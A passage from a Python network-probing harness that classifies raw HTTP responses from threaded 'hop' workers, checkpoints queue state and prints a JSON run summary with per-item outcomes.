            if len(buf) - len(chead) <= 4 and not rest:
                rec["kind"] = "hollow39"
                _count("hollow39")
            else:
                rec["kind"] = "no_http_resp"
            rec["head_len"] = len(buf)
            s.close()
            return None, rec, None
        _count("http_resp")
        b = r.get("body") or b""
        rec["status"] = r.get("status")
        rec["blen"] = len(b)
        rec["sha8"] = sha8(b)
        rec["anchor"] = b"release-54" in b
        rec["hdrs"] = _hdr_summary(r)
        rec["prefix"] = b[:160].decode("latin1", "replace").replace("\n", "\\n")
        rec["kind"] = "window_candidate"
        return s, rec, r
    except Exception as exc:
        rec["kind"] = "err"
        rec["err"] = "%s: %s" % (type(exc).__name__, str(exc)[:120])
        _count("timeout")
        try:
            if s is not None:
                s.close()
        except Exception:
            pass
        return None, rec, None


def state_ticker(state):
    while not STOP.is_set() and time.time() < DEADLINE:
        time.sleep(STATE_EVERY_S)
        save_state(state, tag="tick")


def load_resume():
    """No index checkpoint: the 56-item list IS the resume state.

    On start every item of resume_items_9913b.json is pending; nothing is
    carried over from the previous index-based state file (that index arithmetic
    was the source of the 391 lost items in run 51776413959).
    """
    return {"loaded": ITEMS_TOTAL}, "items_list"


def main():
    global OUTF, HOPS, ITEMS_TOTAL
    OUTF = open(OUT, "a")
    if not USE_EXTRA_HOPS:
        HOPS = PRIMARY_HOPS
    queues = build_queues()
    ITEMS_TOTAL = len(queues["20001"])
    resume, rsrc = load_resume()
    state = {k: {"pending": list(v), "inflight": {}, "done": set(),
                 "requeues": {}}
             for k, v in queues.items()}
    log({"phase": "start", "nonce": BASE_NONCE,
         "runner": os.environ.get("RUNNER_NAME"),
         "hops_n": len(HOPS), "hops": HOPS,
         "burst_k": BURST_K, "outer_timeout": OUTER_TIMEOUT,
         "head_timeout": HEAD_TIMEOUT, "resp_timeout": RESP_TIMEOUT,
         "tasks": ITEMS_TOTAL,
         "resume_from": rsrc or "fresh",
         "pending": len(state["20001"]["pending"]),
         "items_total": ITEMS_TOTAL,
         "deadline_s": round(DEADLINE - time.time(), 1)})
    save_state(state, tag="start")
    ticker = threading.Thread(target=state_ticker, args=(state,), daemon=True)
    ticker.start()
    ths = [threading.Thread(target=hop_worker, args=(hp, state), daemon=True)
           for hp in HOPS]
    for t in ths:
        t.start()
    for t in ths:
        t.join(timeout=max(1.0, DEADLINE - time.time() + 15))
    STOP.set()
    done_n = len(state["20001"]["done"])
    pending_left = len(state["20001"]["pending"]) + len(state["20001"]["inflight"])
    dist = outcomes_dist()
    missing_list = sorted({t[2] for t in queues["20001"]} - set(state["20001"]["done"]))
    summary = {"nonce": BASE_NONCE, "tasks": ITEMS_TOTAL,
               "processed": done_n,
               "completed": done_n >= ITEMS_TOTAL and pending_left == 0,
               "pending_left": pending_left,
               "missing_oi": missing_list,
               "outcomes": dist,
               "counts": dict(COUNTS),
               "items": [ITEM_RESULTS.get(oi) for oi in
                         sorted(ITEM_RESULTS.keys())],
               "resume_from": rsrc or "fresh",
               "hops_n": len(HOPS)}
    save_state(state, tag="summary")
    print("SUMMARY_9913B " + json.dumps(summary, ensure_ascii=False), flush=True)
    log({"phase": "summary", **{k: v for k, v in summary.items()
                                if k != "items"}})


if __name__ == "__main__":
    main()
